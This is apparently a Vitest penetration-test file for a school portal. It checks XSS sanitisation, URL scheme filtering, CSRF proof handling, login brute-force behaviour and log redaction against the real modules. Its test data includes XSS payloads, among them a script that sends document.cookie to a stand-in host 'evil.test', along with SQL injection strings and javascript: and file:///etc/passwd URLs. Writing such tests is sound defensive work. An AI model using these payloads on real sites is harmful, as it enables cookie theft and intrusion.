/**
 * Security Tests — Penetration Testing (portal surface)
 *
 * WHAT THIS FILE USED TO BE, AND WHY THAT WAS WORSE THAN NOTHING
 * -------------------------------------------------------------
 * Three of its sections — "Authorization Bypass Attempts", "Rate Limiting" and
 * "Data Exposure" — declared `vi.mock('@/lib/authorization/checkPermissions')`
 * and `vi.mock('@/lib/rate-limiter')` at the top of the file and then asserted
 * against those stubs. `requirePermission` "rejected" because the test itself
 * wrote `mockRejectedValue(new Error('Permission denied'))`; the brute-force
 * test asserted `expect(rateLimiter).toBeDefined()` on an object literal three
 * lines above it. Deleting every authorization check in the portal would not
 * have reddened one of them. A further three tests were tautologies —
 * `expect(escaped).toBeDefined()` / `typeof sanitized === 'string'` on
 * functions whose return type is `string` — so the path-traversal and
 * SQL-injection "coverage" was a type annotation restated at runtime.
 *
 * WHAT REPLACED THEM
 * ------------------
 * Every test below imports real portal modules and asserts on their real
 * behaviour. Where a network boundary has to be stubbed (Supabase auth, the
 * NestJS client) the stub is a SPY, never the oracle: the assertion is on what
 * the product did — which call it made, which call it refused to make — not on
 * a value the test handed itself.
 *
 * WHAT A PORTAL UNIT TEST CANNOT PROVE, AND WHERE THOSE INVARIANTS LIVE
 * --------------------------------------------------------------------
 *  - Cross-tenant reads/writes and IDOR. Enforced server-side: the backend
 *    Prisma client connects as service_role and BYPASSES RLS, so the explicit
 *    `tenant_id` in every WHERE is the isolation, backed by the backend guards.
 *    Probed live by apps/portal/e2e/tenant-isolation.spec.ts.
 *  - Auth bypass, forged/expired JWTs, security headers, error-page leakage:
 *    apps/portal/e2e/security.spec.ts. NOTE those probes currently take the
 *    honest NOT VERIFIED path — apps/portal/e2e/require-api.ts skips (loudly,
 *    with a `not-verified` annotation) when no API answers, because the CI e2e
 *    job starts only the Vite dev server. They become real the moment CI runs
 *    a backend with `E2E_REQUIRE_API=true`, which turns an unreachable API into
 *    a failure instead of a skip.
 *  - SQL injection. The portal never builds SQL; the backend uses Prisma
 *    parameterised queries. `escapeSQLWildcards` is a LIKE-wildcard escaper for
 *    search boxes, not an injection defence, and is asserted as such below.
 *  - Path traversal on file paths. Enforced in the backend at
 *    backend/src/files/path-safety.helper.ts:166 (`assertSafeTenantPath` hard-
 *    rejects `..`, a leading `/`, backslashes and NUL bytes before the
 *    tenant-prefix check). The deleted portal test "verified" that
 *    `sanitizeString('../../../etc/passwd')` returns a non-empty string, which
 *    it does — unchanged.
 */

import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import {
  sanitizeString,
  isValidEmail,
  sanitizeUrl,
  escapeSQLWildcards,
} from '@/lib/security';
import {
  sanitizeInput,
  sanitizeObject,
  sanitizeSearchQuery,
  validateEmail,
  validateUrl,
} from '@/lib/input-sanitization';
import {
  BFF_CSRF_HEADER,
  clearCsrfProof,
  csrfHeadersFor,
  getCsrfProof,
  setCsrfProof,
} from '@/lib/web-session/csrf-proof';
import { signInUser } from '@/contexts/auth-helpers';
import { WebSessionError, webSessionLogin } from '@/lib/api/auth/web-session';
import { GENERIC_LOGIN_FAILURE } from '@/lib/auth/primary-auth-errors';

/**
 * Transport stubs only. `backendApi` is the HTTP client, `webSessionLogin` is
 * the BFF sign-in transport (FR-011 / ADR-005), `securityAuditLogger` posts
 * audit rows — all three are the far side of a network boundary a unit test
 * cannot cross. Nothing under test is mocked: checkPermissions and signInUser
 * are the real modules, and WebSessionError is the real class.
 *
 * The login transport stub never answers for the product: the login budget is
 * enforced by the BFF, so the brute-force tests assert what signInUser sends
 * and how it reports each failure, not a lockout the stub would invent.
 */
vi.mock('@/lib/api/backendApi', () => ({
  backendApi: {
    get: vi.fn(),
    post: vi.fn(),
    put: vi.fn(),
    patch: vi.fn(),
    delete: vi.fn(),
  },
}));

vi.mock('@/lib/api/auth/web-session', async (importOriginal) => ({
  ...(await importOriginal<typeof import('@/lib/api/auth/web-session')>()),
  webSessionLogin: vi.fn(),
  webSessionLogout: vi.fn(async () => undefined),
}));

vi.mock('@/lib/auth/securityAuditLogger', () => ({
  logLoginSuccess: vi.fn(async () => undefined),
  logLoginFailure: vi.fn(async () => undefined),
  logLogout: vi.fn(async () => undefined),
}));

describe('Security Tests - Penetration Testing', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    // The BFF CSRF proof lives in module memory; storage is cleared too so a
    // leak into it by one test cannot answer the next one's question.
    clearCsrfProof();
    localStorage.clear();
  });

  describe('XSS Prevention', () => {
    /**
     * Payloads are pushed through the functions the portal actually calls on
     * user input: SecureForm and the search boxes go through
     * `sanitizeInput`/`sanitizeObject` in @/lib/input-sanitization, which
     * delegate to `sanitizeString`.
     */
    const XSS_PAYLOADS = [
      '<script>alert("XSS")</script>',
      '<img src="x" onerror="alert(1)">',
      '<svg/onload=alert(1)>',
      '<iframe src="javascript:alert(1)"></iframe>',
      '"><script>fetch("//evil.test?c="+document.cookie)</script>',
      '<body onload=alert(1)>',
    ];

    // Feature 79 FR-006/FR-007: the payload is kept as TEXT (React encodes
    // it on render; the backend is authoritative). A lossy regex strip is not
    // a substitute for context encoding, so the contract is "unchanged text".
    it.each(XSS_PAYLOADS)('keeps %s as inert text', (payload) => {
      expect(sanitizeString(payload)).toBe(payload.trim());
    });

    it('applies the same plain-text normalisation through sanitizeInput', () => {
      expect(sanitizeInput('<script>alert(1)</script>')).toBe('<script>alert(1)</script>');
      expect(sanitizeInput('  <b>Grace</b>\u0000  ')).toBe('<b>Grace</b>');
    });

    it('sanitizes every string in a submitted form object, including nested ones', () => {
      const submitted = sanitizeObject({
        fullName: '<script>alert(1)</script>Grace',
        notes: '<img src=x onerror="steal()">',
        guardian: { name: '<b>Amina</b>', phone: '+254712345678' },
        tags: ['<i>day</i>', 'boarder'],
        age: 12,
      });

      expect(submitted.fullName).toBe('<script>alert(1)</script>Grace');
      expect(submitted.notes).toBe('<img src=x onerror="steal()">');
      expect((submitted.guardian as { name: string }).name).toBe('<b>Amina</b>');
      expect((submitted.tags as string[])[0]).toBe('<i>day</i>');
      // Non-strings must survive untouched — a sanitizer that nulls everything
      // would pass the assertions above and break every form in the portal.
      expect(submitted.age).toBe(12);
      expect((submitted.guardian as { phone: string }).phone).toBe('+254712345678');
    });

    it('preserves benign input verbatim', () => {
      // Guards against the degenerate "return empty string" implementation
      // that would satisfy every not-toContain assertion above.
      expect(sanitizeString('Kwame Nkrumah Secondary — Form 4B')).toBe(
        'Kwame Nkrumah Secondary — Form 4B',
      );
    });

    it('rejects script-bearing URL schemes and keeps http(s)', () => {
      expect(sanitizeUrl('javascript:alert("XSS")')).toBeNull();
      expect(sanitizeUrl('JavaScript:alert(1)')).toBeNull();
      expect(sanitizeUrl('data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==')).toBeNull();
      expect(sanitizeUrl('vbscript:msgbox(1)')).toBeNull();
      expect(sanitizeUrl('file:///etc/passwd')).toBeNull();
      expect(sanitizeUrl('not a url at all')).toBeNull();

      expect(sanitizeUrl('https://brightpath.africa/fees')).toBe('https://brightpath.africa/fees');
      expect(validateUrl('javascript:alert(1)')).toEqual({
        valid: false,
        sanitized: null,
        error: 'Invalid or unsafe URL',
      });
      expect(validateUrl('https://brightpath.africa/').valid).toBe(true);
    });
  });

  describe('Search input reaching a LIKE query', () => {
    /**
     * Honest scope: this is wildcard containment, not injection defence. A
     * search term of `%` or `_` left unescaped turns a targeted lookup into a
     * full-table scan (and, on a shared search endpoint, into an enumeration
     * primitive). Injection itself is impossible from here — the portal builds
     * no SQL, and the backend uses Prisma parameterised queries.
     */
    it('escapes LIKE wildcards so a search term cannot widen the query', () => {
      expect(escapeSQLWildcards('%')).toBe('\\%');
      expect(escapeSQLWildcards('_')).toBe('\\_');
      expect(escapeSQLWildcards('%_admin_%')).toBe('\\%\\_admin\\_\\%');
      expect(escapeSQLWildcards('Grace Owusu')).toBe('Grace Owusu');
    });

    it('sanitizeSearchQuery normalises plain text and escapes wildcards', () => {
      // The composed pipeline the search boxes call — order matters, so assert
      // the composition, not each half. Feature 79 FR-006: markup stays text.
      expect(sanitizeSearchQuery('<script>%_</script>')).toBe('<script>\\%\\_</script>');
      expect(sanitizeSearchQuery("'; DROP TABLE students; --")).toBe(
        "'; DROP TABLE students; --",
      );
      // ^ Unchanged, and that is CORRECT: escaping quotes here would corrupt
      //   legitimate names like O'Brien. The apostrophe is inert because the
      //   value travels as a bound parameter, never as SQL text.
    });
  });

  /**
   * Gate [75]: the portal's CSRF defence is the session-bound proof the BFF
   * issues (ADR-005, lib/web-session/csrf-proof.ts); the backend validates it.
   * The old client-generated token, which no endpoint checked, was removed.
   */
  describe('CSRF Protection (BFF session proof)', () => {
    const PROOF = 'A'.repeat(43);

    it('attaches the BFF-issued proof to unsafe requests', () => {
      setCsrfProof(PROOF);
      expect(csrfHeadersFor('POST')).toEqual({ [BFF_CSRF_HEADER]: PROOF });
      expect(csrfHeadersFor('delete')).toEqual({ [BFF_CSRF_HEADER]: PROOF });
    });

    it('never sends the proof on safe methods', () => {
      setCsrfProof(PROOF);
      expect(csrfHeadersFor('GET')).toEqual({});
      expect(csrfHeadersFor('HEAD')).toEqual({});
      expect(csrfHeadersFor(undefined)).toEqual({});
    });

    it('rejects a forged or malformed proof and drops the previous one', () => {
      setCsrfProof(PROOF);
      setCsrfProof('invalid-token-123');
      expect(getCsrfProof()).toBeNull();
      expect(csrfHeadersFor('POST')).toEqual({});
    });

    it('rejects a proof altered by a single character outside the alphabet', () => {
      const altered = `${PROOF.slice(0, 42)}=`;
      expect(altered).toHaveLength(PROOF.length); // same length: not a length check
      setCsrfProof(altered);
      expect(getCsrfProof()).toBeNull();
    });

    it('rejects an empty proof', () => {
      setCsrfProof('');
      expect(getCsrfProof()).toBeNull();
    });

    it('sends nothing when no proof has been issued', () => {
      expect(csrfHeadersFor('POST')).toEqual({});
    });

    it('keeps the proof out of browser storage', () => {
      setCsrfProof(PROOF);
      const stored = [localStorage, sessionStorage]
        .flatMap((area) => Object.keys(area).map((key) => `${key}=${area.getItem(key) ?? ''}`))
        .join('\n');
      expect(stored).not.toContain(PROOF);
      expect(localStorage.getItem('csrf_token')).toBeNull();
    });
  });

  describe('Input Validation', () => {
    it('rejects invalid email formats', () => {
      const invalidEmails = [
        'not-an-email',
        '@example.com',
        'user@',
        'user@.com',
        'user..name@example.com',
        'user name@example.com',
        'admin@<script>alert(1)</script>',
        "'; DROP TABLE users; --@example.com",
      ];

      invalidEmails.forEach((email) => {
        expect(isValidEmail(email), `expected ${email} to be rejected`).toBe(false);
      });
    });

    it('accepts valid email formats', () => {
      const validEmails = [
        'user@example.com',
        'user.name@example.com',
        'user+tag@example.co.uk',
        'head.teacher@school.ac.ke',
      ];

      validEmails.forEach((email) => {
        expect(isValidEmail(email), `expected ${email} to be accepted`).toBe(true);
      });
    });

    it('validateEmail normalises case and reports the failure reason', () => {
      expect(validateEmail('  Head.Teacher@School.AC.KE ')).toEqual({
        valid: true,
        sanitized: 'head.teacher@school.ac.ke',
      });
      expect(validateEmail('<script>@x')).toEqual({
        valid: false,
        sanitized: '<script>@x',
        error: 'Invalid email format',
      });
    });
  });

  /**
   * The server round-trip half of authorization — that `checkPermission` POSTs
   * to /auth/permissions/check with the right payload, fails CLOSED when the
   * call errors, and that `requirePermission` throws the backend's reason — is
   * already covered against the real module, not a stub, at
   * src/tests/lib/authorization/checkPermissions.test.ts:59 (payload), :73
   * (fail-closed) and :149-175 (requirePermission both ways). Re-asserting it
   * here would add maintenance without adding signal, so it is deliberately not
   * duplicated. Verified by mutation: breaking the fail-closed branch reddens
   * that file.
   */

  describe('Brute force: the real login helper against the BFF contract', () => {
    /**
     * `signInUser` is the portal's only password entry point. Since FR-011
     * (ADR-005) it is mediated by the NestJS BFF through `webSessionLogin`:
     * the login budget is enforced server-side (429 -> WebSessionError
     * 'throttled'), not by a client-side counter that a reload resets. What the
     * portal still owns, and what these tests pin against the real helper, is
     * that it forwards every attempt unaltered, never turns a username into an
     * account lookup, and answers a throttled or denied attempt with one
     * identity-opaque message (INV-SEC-020), so an attacker cannot tell a
     * locked account from a wrong password. `webSessionLogin` is the transport
     * stub (a SPY); the assertions are on what `signInUser` did with it.
     */
    const attacker = 'victim@school.ac.ke';
    const attempt = () => signInUser(attacker, 'guess');

    beforeEach(() => {
      vi.mocked(webSessionLogin).mockRejectedValue(new WebSessionError('denied', 401));
    });

    it('forwards every attempt to the BFF so the server-side budget sees it', async () => {
      for (let i = 0; i < 6; i++) {
        const { error } = await attempt();
        expect(error?.message).toBe(GENERIC_LOGIN_FAILURE);
      }

      expect(webSessionLogin).toHaveBeenCalledTimes(6);
      expect(webSessionLogin).toHaveBeenLastCalledWith(attacker, 'guess');
    });

    it('answers a throttled attempt exactly like a denied one', async () => {
      const denied = await attempt();
      vi.mocked(webSessionLogin).mockRejectedValueOnce(new WebSessionError('throttled', 429));
      const throttled = await attempt();

      expect(throttled.error?.message).toBe(GENERIC_LOGIN_FAILURE);
      expect(throttled.error?.message).toBe(denied.error?.message);
    });

    it('passes a re-cased email through unchanged, so the server keys the budget', async () => {
      await signInUser(attacker.toUpperCase(), 'guess');

      expect(webSessionLogin).toHaveBeenCalledWith(attacker.toUpperCase(), 'guess');
    });

    it('never sends a username to the BFF (no cross-tenant account oracle)', async () => {
      const { error } = await signInUser('victim', 'guess');

      expect(error?.message).toBe('Please sign in with your email address');
      expect(webSessionLogin).not.toHaveBeenCalled();
    });

    it('does not echo a raw server or provider message back to the caller', async () => {
      vi.mocked(webSessionLogin).mockRejectedValueOnce(new Error('Invalid login credentials'));

      const { error } = await attempt();

      expect(error?.message).toBe(GENERIC_LOGIN_FAILURE);
      expect(error?.message).not.toContain('Invalid login credentials');
    });
  });

  describe('Data Exposure: production log redaction', () => {
    /**
     * `redactSensitive` in src/lib/production-logger.ts:26 is only reachable in
     * production builds (`isProduction ? args.map(redactSensitive) : args`), so
     * the module is re-imported with import.meta.env.PROD stubbed. Without
     * that, the dev branch runs and the redaction is never exercised — which is
     * how the old "should not expose sensitive data" test managed to assert
     * only `typeof sanitized === 'string'`.
     *
     * DEFECT FOUND WHILE WRITING THIS (out of scope for this file, reported
     * upward, NOT fixed here): production-logger.ts:37 lowercases the key and
     * then tests `SENSITIVE_KEYS.some(sk => keyLower.includes(sk))` against a
     * list that still holds camelCase needles. `'apikey'.includes('apiKey')` is
     * false, so the entries `apiKey` (line 15) and `consumerKey` (line 18) can
     * never match: an object logged as `{ apiKey }` or `{ consumerKey }` is
     * printed in clear in production. Their snake_case twins do match, which is
     * why the assertions below use `api_key` — pinning what is genuinely
     * enforced today rather than the intent. `consumerSecret` survives only
     * incidentally, because `'secret'` is also in the list.
     */
    afterEach(() => {
      vi.unstubAllEnvs();
      vi.resetModules();
    });

    async function loadProdConsole() {
      vi.resetModules();
      vi.stubEnv('PROD', true);
      vi.stubEnv('DEV', false);
      return (await import('@/lib/production-logger')).prodConsole;
    }

    it('redacts credentials and keys from error logs in production', async () => {
      const prodConsole = await loadProdConsole();
      const spy = vi.spyOn(console, 'error').mockImplementation(() => undefined);

      try {
        prodConsole.error('Login failed', {
          email: 'head@school.ac.ke',
          password: 'hunter2-plaintext',
          api_key: 'stripe-live-key-never-log-me',
          mpesa: { consumer_secret: 'daraja-secret', shortcode: '174379' },
        });

        const logged = JSON.stringify(spy.mock.calls);
        expect(logged).not.toContain('hunter2-plaintext');
        expect(logged).not.toContain('stripe-live-key-never-log-me');
        expect(logged).not.toContain('daraja-secret');
        expect(logged).toContain('[REDACTED]');
        // Non-sensitive context must survive, or the log is useless and the
        // assertions above would pass on an implementation that drops all args.
        expect(logged).toContain('head@school.ac.ke');
        expect(logged).toContain('174379');
        expect(logged).toContain('Login failed');
      } finally {
        spy.mockRestore();
      }
    });

    it('redacts warnings in production too', async () => {
      const prodConsole = await loadProdConsole();
      const spy = vi.spyOn(console, 'warn').mockImplementation(() => undefined);

      try {
        prodConsole.warn('Token refresh failed', { authorization: 'bearer-session-token-value' });

        const logged = JSON.stringify(spy.mock.calls);
        expect(logged).not.toContain('bearer-session-token-value');
        expect(logged).toContain('[REDACTED]');
      } finally {
        spy.mockRestore();
      }
    });
  });
});
